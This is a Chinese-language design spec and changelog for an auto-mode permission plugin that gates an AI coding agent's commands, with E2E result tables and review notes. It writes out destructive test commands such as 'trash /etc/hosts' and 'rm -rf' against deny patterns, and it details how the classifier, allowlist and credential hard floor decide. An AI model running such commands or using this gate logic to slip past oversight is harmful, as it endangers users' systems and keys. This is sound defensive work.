- **不做的事（刻意）**：不给客户端半边猜新锚点；不把 `icon` 支持做成插件运行时能力（那是宿主职责）。宿主与客户端两半都原生支持后，脚本即可删除。**2026-11-25 修订边界**：「不猜」指**没实测过的形态**一律只报不改；**已在本机逐字节实测的形态**（`0.2.2-rc.5` minified）按第二套锚点正式声明——两者不矛盾，判断标准是「锚点是否落在真实产物字节上」，不是「形态新不新」。
- **本轮 E2E 结果表（2026-10-17，隔离实例：`HOME` 与 `DSH_HOME` 同时隔离，宿主 `0.2.1-rc.2`）**：

  | # | 链 | 结果 | 证据 |
  |---|---|---|---|
  | A1 | 加载 | ✅ | composed 树出现 `- id: auto-mode`；隔离 home 审计日志首行 `event:boot … dsh-automode v0.17.0 active (failClosed=true, preExecute=true)` |
  | A2 | 进入 auto mode | ✅ | 驱动走真实命令路径 `ctx.commands.execute(agent,'/auto')` → `command/run{name:"auto",source:{kind:"user"}}` → `command/done{kind:"success","Auto mode enabled."}` → `permission/preset{preset:"auto-mode"}`；注入落 `agent/inbox/spliced`/`user/message` 且 `source:{kind:"plugin:auto-mode"}` |
  | A4 | 提权请求下的放行 | ⚠️ **部分**（口径已按复核收紧） | 真实回合里闸门确实介入：`pre-execute-bashop(esc=true, cwd=/tmp/dsh-e2e-ws)` → `pre-execute-allow` → `decision allowed-once`（reason 为提权理由原文）→ 目标文件 `/tmp/…/out.txt` 真写出（`hello-021`）→ `turn/end{kind:completed}`。**但这一轮走的是单 token 快路径（`one-token filter: routine/safe action`），没有触达 `curated allowPath` → `approval-bridge auto-allowed` 那条专门通路**；且 `pre-execute-bashop` 记的是 `bashDests=[]`——`printf … > <path>` 的**重定向写目标没有被提取**（见「已知问题」）。因此「allowPaths 信任通路已活体验证」**不成立**，只能记「闸门+答复器+文件写出在真回合里成立」 |
  | A5 | 会话格式 | ✅ | `npm run test:v4` PASS；活体消息里 `role:"tool"` ×2（v4 原生 tool 消息） |
  | C | `auto-mode:allowlist` 段 | ✅（位置更正） | 出现在**模型可见的 runtime-context 消息**（`role:user`），不是宿主 `system/message`；宿主自己的 system prompt 里没有这一段 |
  | A3 | deny 层活体拦下 | ⛔ 未跑（如实标注） | 为避开「让自主 agent 首次即申请全权限 + 执行删除类命令」，本轮提示只保留一条 `/tmp` 写文件命令；该形状被本插件分类器两次拒绝、熔断器跳闸后由用户授权的最简版通过。deny/删除守卫的命中改为**离线验证**（`mv /etc/<不存在路径>` 命中 deny 正则、`rm -rf /tmp/<不存在目录>` 命中删除守卫）。**结论：A3 在本宿主上未做活体验证，代码零改动，历史 0.1.7 轮次有活体记录** |
  | B | 熔断跳闸注入 / 另一条权限探测分支 / 非 auto-mode 不干预 | — | 仍按既有结构断言替代（本轮未触及这些路径；理由同既往） |
- **独立 review（2026-10-18）**：**无【严重】**；2【中等】+ 8【轻微】。逐条独立核验后处置：
  - 【中等】**「在 `0.2.1-rc.2` 上通过类型检查」不成立** → **采纳（成立）**。`npm run typecheck` 跑的是仓库 devDependency `0.1.0-rc.8`；我用同一配方（`src`+`tsconfig` 复制到临时树、`@deepseek-ai/*` 指向 0.2.1）复现出 12 条类型错误。README 中英、spec 证据表全部改为如实表述，并新增「已知问题」条目 + 待办（TypeScript 面的修法留待后续版本，本版坚持 `src/` 零改动）。
  - 【中等】**`<0.3.0-0` 并不覆盖实测宿主 `0.2.1-rc.2`** → **采纳（成立）**。用宿主自带 semver 实测：`0.2.1-rc.2` false、`0.2.0/0.2.5` true、`0.1.7-rc.2` 在旧范围下同样 false。README 中英、CHANGELOG 两半、spec 三处改为「覆盖 0.2.x **正式版**；预发布宿主受 semver 预发布规则限制不在范围内（旧范围对 0.1.7-rc.2 亦然）；`dsh plugin add`（pnpm）评估范围但只告警照装，npm 式安装硬失败」。
  - 【中等·跨家族 review 追加】**「经 profile 安装不校验 peer 范围」这句被实测推翻** → **采纳（成立）**。我用 pnpm 12.4.1 复现：`file:` 依赖 + `peerDependencies: host >=0.1.0-rc.6 <0.3.0-0`、host 版本 `0.2.1-rc.2` → 输出 `[WARN] Issues with peer dependencies found` 且 exit 0、依赖照装。即「结论（预发布宿主可用）」成立，但「机制（根本不校验）」是错的；四处措辞已改，见上一条。
  - 【轻微】**`native` 合流三种原因、措辞会误导** → **部分采纳**：提示语改为「no backup sidecar reproduces this file」（覆盖「无 sidecar」与「复现不出」两种），细分两种原因**不做**（方向安全、收益低），记入「已知问题」。
  - 【轻微】**半原生宿主被静默判 native** → 采纳为已知限制：schemastery 的 `z.object` 不剥离未声明键，`optionOf` 仍拿得到 `icon`，丢的只是 schema 校验；记入「已知问题」，不在本版修。
  - 【轻微】**预检通过但 `applyEdits` 失败时明细为空** → **采纳并修**：补兜底文案。
  - 【轻微】**退出码 1 的定义与实现不一致** → **采纳并修**：头注释把「没找到目标」并入 1。
  - 【轻微】**stale-sidecar 用例只跑 dry-run** → **采纳并修**：新增一条**真跑**用例，断言宿主字节与那份陈旧 sidecar 都逐字节不变（自测 30 → 31）。
  - 【轻微】**一条只断言日志措辞** → 不改（相邻用例已做字节断言，单独看可接受）。
  - 【轻微】**多 target 时尾部结论不精确 + `clientSettled` 含死分支** → **采纳并修**：`clientBroken` 优先于 `clientNeedsWork`，并删掉客户端的 `native` 死分支（附注释说明为何客户端不可能 native）。
  - 【轻微】**README 测试清单没跟上 / spec 新增行进本机 provider 名** → 前者**已修**（中英）；后者**有意保留**：spec 是设计真相，同类信息在既有条目里本就有，隐私门禁（tracked 树）已通过。
  - review 中「补丁安全面未退化」「native/already 判据没有现实的冒领路径」「新测试经变异实测确实会变红」「中英等价」「semver 上界正确」等结论我逐条复核认可。
  - **第二轮：跨模型家族 review（GLM 5.3 Flash，2026-10-18）**：同样**无【严重】**；追加 1【中等】（上方「经 profile 安装不校验 peer」）已实测复现并修，2【轻微】（归属判据是 UTF-8 文本比较、计数检查缺 count≥2 用例）分别按「加半句说明」与「不修（非承重：误判只影响措辞，两条分支都不写文件）」处置。该轮还独立复现了「12 条类型漂移」（其探针多出 3 条布局伪象，用同布局对照组剔除后与记录精确一致）。
- **血经验（本轮，供下次复用）**：① 隔离 home 若在 `~/.dsh-e2e`（工作区外），子代理与主代理都写不进去，`launch` 必须由有提权的一侧执行；② 真回合的路由必须显式给 `E2E_PROVIDER/E2E_MODEL`，且**该 provider 必须在隔离 profile 里有适配器**——`ocg-1` 在 base 配置里没有适配器（`NO_ADAPTER`），`opencode-go-chat` 无 `deepseek-flash`（`UNKNOWN_MODEL`），本机可用的是 `deepseek-official/deepseek-flash`；③ 隔离实例的 `decisions.jsonl` 里可能有**上一轮旧宿主**的 `pre-execute-allow`/`decision` 行（时间戳与会话 ID 不同），取增量时必须按时间戳切开，否则会把旧证据当本轮绿证。
- **发布**：MINOR（`feat`）—— 对使用者是「支持范围变宽」，插件审批行为无变化。

### v0.16.1（2026-09-28）：`ask_user_question` 答复在 dsh ≥ 0.1.7-rc.2 上不再进入意图窗口（已实现）

- **来源**：2026-09-28 真实使用中暴露——用户在被闸门拒绝后按提示用 `ask_user_question` 明确确认了「停 launchd 网关 + 全局装 `openclaw@2026.9.6`」四条命令，**确认后那条命令仍被拒两次**，reason 只说「用户只问了为什么」。核实结论：**是真 bug**（不是分类器任性，也不是缓存）——判定输入压根没收到答复。
- **根因与证据**：见「已知问题 / 待办 → ★ `ask_user_question` 的答复…」条目（含 v3/v4 消息形态对照表、全会话内容块普查、`seq 217/218` 与 8 秒后再次被拒的时间线）。两次拒绝的 reason 措辞不同 ⇒ **不是缓存重放**，是两次**真实的模型调用**都只看到原始提问。
- **性质**：**宿主换形导致的兼容回归**，与 v0.15.4（issue #3）同族但层面不同 —— v0.15.4 修的是**注入消息的准入**（source kind），这一条是**读取历史消息时的信封解析**；v0.15.4 只扫了「我们写出去的消息」，没扫「我们怎么读别人（宿主）写的消息」，所以同一代宿主变更从另一个入口又漏了一次。教训：**跨版本兼容要按「双向」核对**——写出的消息形态与读入的消息形态都要过一遍真实日志对照。
- **修复与测试**：见上文「已知问题」条目的「修复实现（v0.16.1）」与「回归测试实现（v0.16.1）」两段（信封无关的两条通道 + callId 三处取法 + 硬约束不变 + 真实 fixture 的取证边界）。落码顺序遵循「spec 先行」：本节先于代码提交。
- **影响面（如实标注）**：直接人话授权不受影响；受影响的是**经由 `ask_user_question` 给出的授权**（本机是闸门给用户的常规建议路径 —— `prompt.ts` 明确要求「让用户用 ask_user_question 确认」，所以这条路径失效会形成「照闸门说的做，还是过不去」的死循环，属高优先级）。
- **复现/验证配方（可复用）**：`~/.dsh/sessions/<workspace>/<session>/session.v4.jsonl.zstd` 用 `zstd -dc` 解开 → 数各内容块类型（`tool-result` 是否为 0）+ 看工具结果消息的 `role`/`source` → 用 `lib/classifier.js` 的 `renderUserIntent(msgs, N)` 直接跑真实消息，看答复行是否出现（离线复现，无需真实闸门）。
- **发布**：PATCH（`fix`）—— 对使用者只有一个行为变化：**经 `ask_user_question` 给出的确认重新对闸门可见**。
- **独立模型家族 review（与主模型不同厂商；2026-09-28）**：**无【严重】、无【中等】**。逐条核验后处理：
  - 【轻微】**`toolResultCallId` 注释与事实不符**（称「v3 没有 message 级字段」，实际 v3 包裹消息**也**带 `source.callId`）→ **采纳**，注释改写为「`source.callId` 两代都有，顶层 `toolCallId` 只在 v4，块内 `toolCallId` 只在 v3」，并保留顺序理由（宿主转换器强制两者一致，故顺序不会分歧）。
  - 【轻微】**`isToolResultCarrier` 放宽了载体判定**（任何含 `tool-result` 块的消息都算，不看来源）→ **采纳并收窄**：载体只认 `role === 'tool'` 或 `source.kind === 'tool'`，**裸 `tool-result` 块不再单独构成载体**。理由：修复前 v3 分支要求 `source.kind === 'tool'`，我的改法一度把「来源说是插件、却带 tool-result 块」的形态也放进来（review 判定真实宿主上不可达，但这是**我引入的放宽**，与 v0.15.1「来源在场但不是 user 即不可信」的立场不一致，收窄成本为零）→ 新增反向断言 `provenance is required for a carrier`（伪造 `plugin:…` 来源 + 真实 ask callId + 答案载荷 → 必须**不**授权；`source: {}` 同理）。
  - 【轻微】**缺 v4 顶层 `toolCallId` 回退的测试** → **采纳**，新增一例（删掉 `source`、只留顶层字段仍须认出答复）。
  - 【轻微】**`lib/types/config.d.ts` 的 158 行类型生成漂移**（本地 tsc/schemastery 生成物与入库版本不一致，与本次修复无关）→ **本版不回填**（保持 PATCH diff 聚焦），记为待办（见「已知问题」）。
  - 【轻微】**fixture 的 `expectText` 是死字段 / v3 non-ask 的 assistant seq 引用不完整** → **采纳**：`expectText` 改为真断言使用，provenance 补上 `assistant/message seq 78`（同一调用的 `tool/call` 记录在 seq 79）。
- **本轮「完整 E2E 覆盖清单」结果表（2026-09-28，隔离实例：`HOME=/tmp/<x>` 与 `DSH_HOME=/tmp/<x>/.dsh` 同时隔离）**：

  | # | 链 | 结果 | 证据 |
  |---|---|---|---|
  | A1 | 加载 | ✅ | 隔离 profile 的 `--dump-config` 出现 `- id: auto-mode`（含 `allowPaths`）+ `presets.auto-mode`；运行期 `event:boot` 落**隔离 home** 的 `decisions.jsonl`：`dsh-automode v0.16.1 active (failClosed=true, preExecute=true)` |
  | A2 | 进入 auto mode | ✅ | 驱动插件走真实命令路径（`ctx.commands.execute(agent, '/auto', …)`）→ `command/run`/`command/done` 记 `Auto mode enabled.`，注入以 **`{"kind":"plugin:auto-mode"}`** 落 `agent/inbox/spliced`（会话头 `version: 4`）+ `permission/preset` 记录 |
  | A3 | deny 拦下 | ✅ | 真实调用经 `tools/pre-execute`：`pre-execute-deny` 记「matched deny pattern … cmd=\"trash /etc/hosts\"」，工具返回 isError 提示；**`/etc/hosts` mtime 未变**（目标动作确未执行） |
  | A4 | 白名单提权桥接 | ✅ | **真回合**（模型自己请求提权）：`pre-execute-bashop(esc=true, bashDests=[/tmp/…/bridged.txt])` → `pre-execute-allow: curated allowPath` → `approval-bridge: … auto-allowed` → `decision allowed-once`；目标文件真写出（内容 = 源文件）。**零分类器、零人工** |
  | A5 | 会话格式兼容 | ✅ | `npm run test:v4` PASS（189 个真实 v3 会话重开 + 10 条注入记录归一 + 3 次退役形态红对照） |
  | C | **本次改动触达面：意图窗口的信封解析（离线 + 真实历史）** | ✅ | `npm run test:intent`（opt-in，新增）：用**宿主自己的 session-format catalog** 打开**真实历史**（含 v3→v4 迁移 `liftToolResult()`），把真实 `deriveMessages()` 喂给插件——5 条真实 `ask_user_question` 答复 **green 5/5 进意图窗口**，同输入喂 `v0.16.0:lib/classifier.js` **red 0/5**。另有离线红绿：HEAD 版对本机真实 v4 会话消息返回**空窗口**（红）、本版返回答复行（绿） |
  | C | **本次改动触达面：`ask_user_question` 答复 → 提权（端到端活体复现原 bug 场景）** | ✅ | 隔离实例里跑**真实模型回合**（路由 `deepseek-official/deepseek-flash`，密钥仅存在于一次性隔离 home）：模型先调**宿主真实的** `ask_user_question`（本地应答器答「确认执行」，宿主把它记为**真实 tool 消息**），再对**白名单外**路径（`/var/tmp/auto-e2e/out.txt`）发起带提权的 `mkdir … && cp …`。结果：`pre-execute-allow` 的**分类器理由原文** = 「The user explicitly confirmed this exact copy command (mkdir -p /var/tmp/auto-e2e && cp … ) **in their answer**」→ `decision allowed-once` → **目标文件真的写出**。**红绿对照**：同一份**活体** `deriveMessages()` 结果喂两版实现——本版意图窗口 = 用户原话 **+ `user: 确认执行 [answering the agent's question: "…"]`**（绿）；`v0.16.0` 版 = **只有用户原话，答复整条不可见**（红，即报告中的 bug 原样复现） |

  - **未跑项与边界（如实标注）**：① **真实浏览器/UI 交互**未跑（本版不触达 UI 与图标；那类改动另行验证）；② B 类两项仍按既有结构断言替代（理由见覆盖清单）。**已从「未跑」转为「已跑」的**：真实**模型回合**（隔离实例里跑通，见 C 行第二条）；A4 的审批侧（同上）。**活体搭法坑（新增，供下次复用）**：① 隔离 profile 里 `ctx.agents.create()` 出来的 agent **不继承** `agent-default-model` 行，必须在 `CreateAgentOptions.agentOptions` 显式给 `provider/model`；② 模型面工具在 web profile 里挂在 **agent-preset realm**，宿主平面取不到，`setup(agentCtx)` 里用 `agentCtx.plugin(<宿主真实工具模块>)` 挂载才拿得到（例如真实 `ask_user_question`）；③ `user-questions/request` 瀑布是 **agent-scoped**，本地应答器必须在 `setup` 的 agent 作用域里注册，挂在根上下文**收不到**（表现为 `NO_PROVIDER`，模型会把它读成"这个工具不存在"）；④ 宿主**拒绝回合外审批**（`approval.request() outside an open turn`），所以 A4 审批侧必须在真回合内驱动。
  - **隔离实例用完已清理**：`/tmp/auto-e2e/`（clonefile 出来的 profile 副本、驱动插件、隔离 home、含那份一次性密钥副本）、`/var/tmp/auto-e2e/` 与仓库内临时的 `/.e2e-old-lib/` 全部 `~/bin/trash` 处理。**密钥处理如实记录**：真实路由密钥（`~/.dsh/.credentials.yaml`）由**用户**在 auto mode 之外拷入一次性隔离 home；插件自身的闸门**两次拒绝**我代为拷贝（`classifier:unsafe`，理由「reading key material is on the hard floor regardless of authorization」）——**硬底线在真实场景里被自己的闸门执行了一次**，这也是本轮的一条实证。

### 未发布（2026-09-26）：0.1.7-rc.2 权限预设图标补丁适配（已实现并验证）

- **范围**：只改 `patches/dsh-permission-preset-icon.mjs`（0.1.7-rc.2 双半边重写）+ 新增 `scripts/patch-icon.test.mjs`（已并入 `npm test`）+ README 双语措辞。**插件运行时行为（`src/` / `lib/`）零改动**，因此不发版、不动 CHANGELOG；补丁脚本随 `files` 发布，下次发版自然带走。
- **审计结论（逐条读码核实，修正 2026-09-25 的保守判断）**：旧补丁的确失效（客户端目标包已搬走、宿主 schema 缩进 3→4 tab）；**typert 线上不需要任何改动**——`permissionPresets.catalog` 的 descriptor 既无 `encode` 也无 `decode`，宿主 `encodeRpcResult`（`codec.encode?.(…) ?? value`）与客户端（`descriptor.result.decode !== void 0 ? … : result.value`）都原样放行，`icon` 直接过线。**这条「线上无需改」的判断后来被活体 E2E 反向证实**：没碰任何 typert/API 文件，客户端就拿到了宿主声明的 `icon`。
- **实现要点**：
  - 宿主：preset schema 加 `icon: z.string()`（schemastery，**不能写 `.optional()`**）+ `optionOf()` 透传（`...spec.icon !== void 0 ? { icon: spec.icon } : {}`）。
  - 客户端：新增 `optionGlyph(option)`，`icon` 为非空字符串时渲染**自带**的 16×16 `svg`——外框是**逐字节取自本代设计集**的 shield path（`M6.59624 2.14853…`，`stroke: currentColor`、`strokeLinejoin: round`、`stroke-width: 1`，与内置 PermissionIcon 外观一致），内层是 `icon` 的填充 path；否则回退 `permissionGlyph(option.value)`。菜单行与当前值触发器两处调用点改为 `optionGlyph(整条 option)`；`optionGlyph(undefined)`（`currentValue === 'custom'` 时会发生）安全返回 undefined。
  - 运行期纪律：`--dry-run` / `--profile`（含 `--profile=x`）/ 未知参数报错退出 2；逐文件**全锚点预检后才写**（任一失配则该文件逐字节不动、退出 1）；写前备份 `<file>.pre-dsh-automode-icon.bak`；marker 幂等；对「已存在别的注入」（`shieldOutline` 或非本补丁的 `optionGlyph`）**拒绝写入**；0.1.7 之前的版本线**只标注跳过**（exit 0），更新的版本仍按锚点尝试。
  - 报告与去重：target 一律按 **realpath** 呈现并按 realpath 去重——本机 `profiles/peakrate-test/node_modules/@deepseek-ai` 是指向 web 的符号链接，若不解析就会把「同一个文件的另一个入口」当成第二个目标（曾把宿主半边误指向真实文件）。
- **活体 E2E（隔离实例，`HOME` + `DSH_HOME` 都在 `/tmp`，profile 由在用 web profile 用 APFS clonefile 克隆）**：真实 `dsh web` 启动**零 warning**；无头 Chromium 驱动真实 UI（`?token=` 握手 + 真实 composer）—— **红**：Auto mode 菜单行与触发器都无 glyph；**绿**：两者都是 `[shield, bolt]`（`path d` 前缀逐字断言），三个内置图标与原生 Auto review 行不回归；**回滚红对照**：把 `.bak` 抄回 → 重启 → 闪电消失（证明渲染确实由本补丁产生）；**补丁幂等**：隔离树二次运行报 `already patched`；**服务端产物**：`/plugins/??…` 返回的整包 bundle 含本补丁 marker，且该组 URL 的 `rev` 随内容变化（缓存自动失效）；`console`/`pageerror`：绿态与第二次红态均为 **0**（首次冷启动红态曾出现一次 React #130「slot entry crashed in conversation.input.model」，第二红态字节完全相同的未补丁产物不再复现 ⇒ 判定为冷启动竞态、与补丁无关，如实记录）。
- **独立模型家族 review（与主模型不同厂商）**：无【严重】级问题。逐条核验后**采纳并修复**：【中等】测试不解析产物 → 新增 `node --check` 断言 + **真实产物副本**的 apply/幂等/篡改红对照三连测；【中等】`--profile` 裸旗标静默失效 → 参数校验（缺值/未知参数 exit 2）；【中等】脚本头「其它版本一律 fails the preflight」与实现不符 → 措辞改为「更早版本标注跳过 / 更新版本按锚点尝试、失配则只报告」；【中等】用户 hook 跑的 `~/.dsh/patches` 副本是 0.1.5 代脚本（postinstall 的图标步骤实为死代码）→ 见「落地动作」；【轻微】`findTargets` 注释的链接层级、测试 5 两个 legacy 触发未独立断言、`process.exit` 可能截断管道输出 → 全部修掉。**拒绝 0 条**（无与项目既定设计冲突的发现）。
- **落地动作状态（2026-09-26 收尾）**：
  - ✅ **在用 web profile 已应用**（用户确认后执行）：`~/.dsh/profiles/web/node_modules/@deepseek-ai/{dsh-permission-presets/lib/index.js, dsh-client-ui-permission-presets/lib/client.js}` 与全局 CLI 树同两文件均已打上（marker 各 1；两侧 `.pre-dsh-automode-icon.bak` 备份就位；二次运行报 `already patched`；两份文件 `node --check` 通过）。**重启 `dsh web` 后闪电生效**（宿主半边启动时读取；客户端半边刷新页面即可）。回滚 = 把 `.bak` 抄回这两个文件。
  - ✅ **postinstall 钩子已同步**（用户明确授权后执行，2026-09-26）：`~/.dsh/apply-dsh-patches.sh` 改为跑**插件随包副本**（新增 `run_patch_file()`，保留名称版 `run_patch()` 供将来用），旧副本 `~/.dsh/patches/dsh-permission-preset-icon.mjs` 已 `~/bin/trash` 退役（`~/.dsh/patches/` 现为空目录）；原钩子备份在 `/tmp/icon-patch-artifacts/apply-dsh-patches.sh.prev.<时间戳>`。**钩子端到端自检通过**：在裸 `PATH=/usr/bin:/bin` 下输出四处 `already patched` + 一行 `skipped (older DSH line)`、退出码 0。
  - 顺带修掉钩子自身的脆弱性：原脚本直接调 `node`，在最小 PATH 下会 `node: command not found` 并被 WARN 文案**误报成「锚点未命中」**（本轮实测；`npm` 跑 postinstall 时会把 node 目录前置到 PATH，所以线上一直没暴露）。现在先 `command -v node`，失败再兜底 `/opt/homebrew/bin/node`、`/usr/local/bin/node`、`~/.npm-global/bin/node`，都找不到才 SKIP 并说明原因。
- **验证边界（如实标注）**：活体 E2E 覆盖 = 隔离实例的真实宿主启动 + 真实模块加载 + 真实浏览器渲染 + 服务端产物字节；**未覆盖** = 官方 Desktop（预期降级：核心插件正常但无图标）、真实 `npm update @deepseek-ai/dsh` 重装路径（用「恢复 pristine 字节」模拟）、以及上条「落地动作」两项（未获授权前）。

### v0.15.4（2026-09-23，已完成）

- **来源**：issue [#3](https://github.com/log-li/dsh-automode/issues/3)（2026-09-22，外部报告）——「Auto Mode 注入的消息用了插件自有的 source kind，DSH session format v4 拒绝非 producer 自有的 durable 消息来源，导致 step 失败/会话历史不可读」。**核实结论：真问题**（非误报），但影响面限于 `dsh ≥ 0.1.7-alpha.1`（dist-tag `alpha`），`0.1.7` 转 stable 即影响全部用户。
- **根因**：注入消息统一用 `source: { kind: 'plugin', plugin: 'auto-mode' }`（7 处：`index.ts`×4、`pre-execute.ts`×2、`classifier.ts`×1）。v3 时代 `plugin` 是 catch-all kind，`dsh-llm` 的 `MessageSourceMap` 明确提供；**v4 起该 kind 被移除**（类型注释：「there is no shared catch-all `plugin` kind」，改为每个 producer 在自己的模块里声明 kind，如第一方 `dsh-agent-loop` 用 `runtime-context`），且新增 `dsh-session-format-v3-to-v4` 的原生准入 `source()` 对 `kind === 'plugin'` 直接抛 `SessionFormatError: format v4 message requires a producer-owned source kind`（准入对全部 durable 消息槽位生效：`user/message`、`system|assistant|tool` 的 `message`、`agent/inbox/spliced` 的 `inserted`、`session/title-llm-request` 的 `messages`）。**v4 宿主上的表现按调用点分两种**：失败会上抛的几处（`writeAutoMode`、`decideAuto` 的两处未包裹注入）把所在 step 一起带垮；`pre-execute` 的两处包在 `try { … } catch { /* best effort */ }` 里，表现为提示被**静默丢弃**（比可见失败更隐蔽）。
- **实测证据**（把 `0.1.7-alpha.2` 各包装进 `/tmp` 探针，直接调 `assertV4RowAdmission` / 发布包内部的 `rewriteV3MessageSource`）：

  | 输入 | v4（0.1.7-alpha.2） | v3（0.1.5-rc.1 本机） |
  |---|---|---|
  | `{kind:'plugin',plugin:'auto-mode'}` | ❌ `user/message` 与 `agent/inbox/spliced` 均 REJECTED | ✅ |
  | `{kind:'plugin:auto-mode'}` | ✅ 两个槽位均 ACCEPTED | ✅ |

  v4 迁移对老日志的归一结果：`{kind:'plugin',plugin:'auto-mode'}` → `{"kind":"plugin:auto-mode"}`；非 `plugin` 的 kind 原样透传。顺带核对：`session.append('permission/preset')` 在 v4 仍属**已知事件类型**（`permission/preset` ∈ `KNOWN_SESSION_EVENT_TYPES`），不是不兼容点。
- **修复**：7 处 source 统一改为 producer-owned kind **`{ kind: 'plugin:auto-mode' }`**（去掉 `plugin` 字段）。**不做版本探测**的理由见「版本支持声明 → 注入消息的来源标识」：该 kind 在 v3/v4 都被接受，且与 v4 迁移老日志的落点完全一致。
- **回归覆盖**：smoke 新增结构断言——harness 捕获的每条注入消息其 `source.kind` 必须是 producer-owned（非空、且不等于退役的 `plugin`），覆盖「启用 auto mode 注入」「熔断跳闸提示」「拒绝解释」三条注入路径（`src` + `lib` 双查，防源码改了产物没重建）。
- **真实历史的迁移/重开验证（用本机 v0.15.x 写下的真实会话日志跑 v4 真实代码路径）**：取 3 个真实 v3 会话（654 / 1133 / 870 事件，含 2 / 4 / 4 条**改动前**写入的注入记录），经 v4 目录的 `createRestore({recovery:'recoverable', validation:'current'})` 逐行喂入并 `finish()`：
  - ✅ 三个会话**全部在 v4 上重开成功**（全部事件级迁移无异常）；
  - ✅ 全部 10 条历史注入记录的 `source.kind` 归一为 **`plugin:auto-mode`**——与本版新写入的值**完全一致**（跨版本不分裂）；
  - ✅ **红对照**：把同一份已迁移为 v4 的产物改回退役形态再编码 → v4 在**编码期**即拒（`format v4 message requires a producer-owned source kind`）——这正是该 bug 在 v4 宿主上的真实失败面（注入连写都写不进去）；
  - ✅ 改用本版形态重新编码/恢复 → 通过。
  - 该检查已固化为 **`npm run test:v4`**（`scripts/e2e-v4-migration.mjs`，opt-in：自动发现 ≥ v4 的 harness 与真实 v3 会话日志，找不到则 SKIP 给指引）。**实测**：本机 171 个真实 v3 会话全部可在 v4 重开，注入记录全部为 `plugin:auto-mode`，红对照照常触发 —— `PASS`。
- **活体 E2E（0.1.7-alpha.2 真机实例，2026-09-23 补做）**：在**完全隔离**的环境里跑真实回合（新规则要求：不用在用的实例）——`DSH_HOME=/tmp/<隔离目录>` + 独立 profile（`@deepseek-ai/dsh-base` + `dsh-headless` + 本插件，独立 `cordis.patch.yml`）+ 独立安装的 `@deepseek-ai/dsh@0.1.7-alpha.2` CLI；用驱动插件调**真实命令路径** `ctx.commands.execute(agent, '/auto', …)`（与客户端敲 `/auto` 同一条命令 → 同一个 `writeAutoMode`），而非伪造注入：
  - ❌ **红（npm 上已发布的 0.15.3）**：`/auto executed: {"kind":"success","text":"Auto mode enabled."}` 之后 `dsh: format v4 message requires a producer-owned source kind`，**exit 1**——用户真实升级路径下的失败面被完整复现。
  - ❌ **红（精确对照：只把 `lib/sources.js` 的 kind 回退成退役形态，其余同本版）**：同样 `exit 1` + 同一报错 ⇒ 变量单一，确认失败**只**由 source kind 引起。
  - ✅ **绿（本版）**：回合正常完成（`exit 0`），真实产物 `session.v4.jsonl.zstd`（会话头 `version: 4`）里 `agent/inbox/spliced` 与随后的 `user/message` 均以 **`{"kind":"plugin:auto-mode"}`** 落库。
  - **边界（如实声明）**：活体只覆盖了 `writeAutoMode` 这条注入路径（即 `/auto` 命令触发的那条）；熔断跳闸提示与拒绝解释两条注入路径**未在活体上逐一触发**（它们与本条共用同一个 `AUTO_MODE_SOURCE` 常量与同一个 `agent.inject`，由 smoke 结构断言覆盖）。隔离环境用完已清理（凭据副本已入回收站）。
- **按「完整 E2E 覆盖清单」补齐的活体结果（2026-09-23，同一隔离实例的第二轮，`HOME` 与 `DSH_HOME` 都隔离）**：

  | # | 链 | 结果 | 证据 |
  |---|---|---|---|
  | A1 | 加载 | ✅ | `--dump-config` 出现 `- id: auto-mode` 与本插件 preset；运行期 `event:boot` 落隔离 home 的 `decisions.jsonl` |
  | A2 | 进入 auto mode | ✅ | `command/run: auto` → 注入以 `plugin:auto-mode` 落 `agent/inbox/spliced` + `user/message`，`exit 0` |
  | A3 | deny 拦下 | ✅ | 硬频带：`pre-execute-deny`（命中 `mv /etc|usr|…` 模式）→ `/etc/hosts` 未被移动、目标文件未生成。**且提示里"用户明确要求"也照拦**——硬底线对任何人不开 |
  | A4 | 白名单提权桥接 | ✅ | `pre-execute-fileop(esc=true,inTree=true)` → `pre-execute-allow: curated allowPath` → `approval-bridge` → `decision allowed-once`；文件真写出，**零分类器零人工** |
  | A5 | 会话格式兼容 | ✅ | `npm run test:v4` PASS（173 个真实会话重开 + 10 条注入记录归一 + 3 次红对照） |
  | B | 审批路径解释注入 / 熔断跳闸注入 | 未活体触发（按清单 B 类替代） | 见「完整 E2E 覆盖清单 → B」：前者实测**造不出**（提示本身即授权 → 分类器正确放行）；两者共用同一常量与同一 `agent.inject`，smoke 7 处调用点断言覆盖 |
  | B | 另一条权限探测分支 / 非 auto-mode 不干预 | 未活体触发（B 类替代） | smoke 的 `legacyEvents` / `projections` 开关 fixture 与门控断言 |

  - **额外观测（同一轮真机）**：分类器的**放行**路径也顺带活体验证——「用户明确要求 + 可逆低影响」的越区写被判 `pre-execute-allow` + `allowed-once`（授权模型在 alpha 宿主上成立）；文件最终没建成是因为 `/usr/local/etc` 需要 root，**不是被插件拦**。
  - **搭法坑（已并入配方）**：驱动插件若用**跨 profile 的相对符号链接**会静默不加载（表现为 `command/run: auto` 缺失 → auto mode 未生效 → 插件完全不介入）；**插件本体仍会 boot**，只看 boot 日志会误判为"已加载即已生效"。
- **变更性质**：**内部契约修复，判定行为零变化**——不改频带、分类器、pre-execute 门与桥接的任何判定，模型可见文本也不变；仅 source 归属标识换名。老宿主 trajectory 来源标签由「Plugin · auto-mode」变为「Plugin:auto-mode」（纯呈现）。

### v0.15.3（2026-09-16，已完成）

- **常驻 agent 指引落地**（2026-09-14 设计，本次实现）：把「写白名单内路径时**首次尝试就带提权**」写进 `auto-mode:allowlist` system-prompt 段落（复用既有 context，不新开），并显式写明三件事：① 白名单内提权**零评审自动放行**（`approval 桥接 → allowed-once`），不会等人工；② **不要裸跑**再等沙箱拒绝后升级；③ **不要因为怕弹窗而回避提权**（信任目标根本没有弹窗）。改动前该知识只在 README 里，模型要靠撞沙箱错误才学到（2026-09-14 end-of-day 实测反模式）。
- **`BREAKER_TRIPPED_HINT` 措辞修正**：原句「a human will be asked to approve it」未限定状态，会被读成「提权永远要人工」。核对决策链后确认**跳闸期间的提权确实走人工**（门在 `!breaker.isTripped` 才进 allowPath 分支、不记桥接），故不整句替换，改为限定式：人工介入**是因为 auto 已暂停**，正常状态下白名单内提权零评审自动放行。详见「关键行为 → Agent 可操作指引」的修正说明。
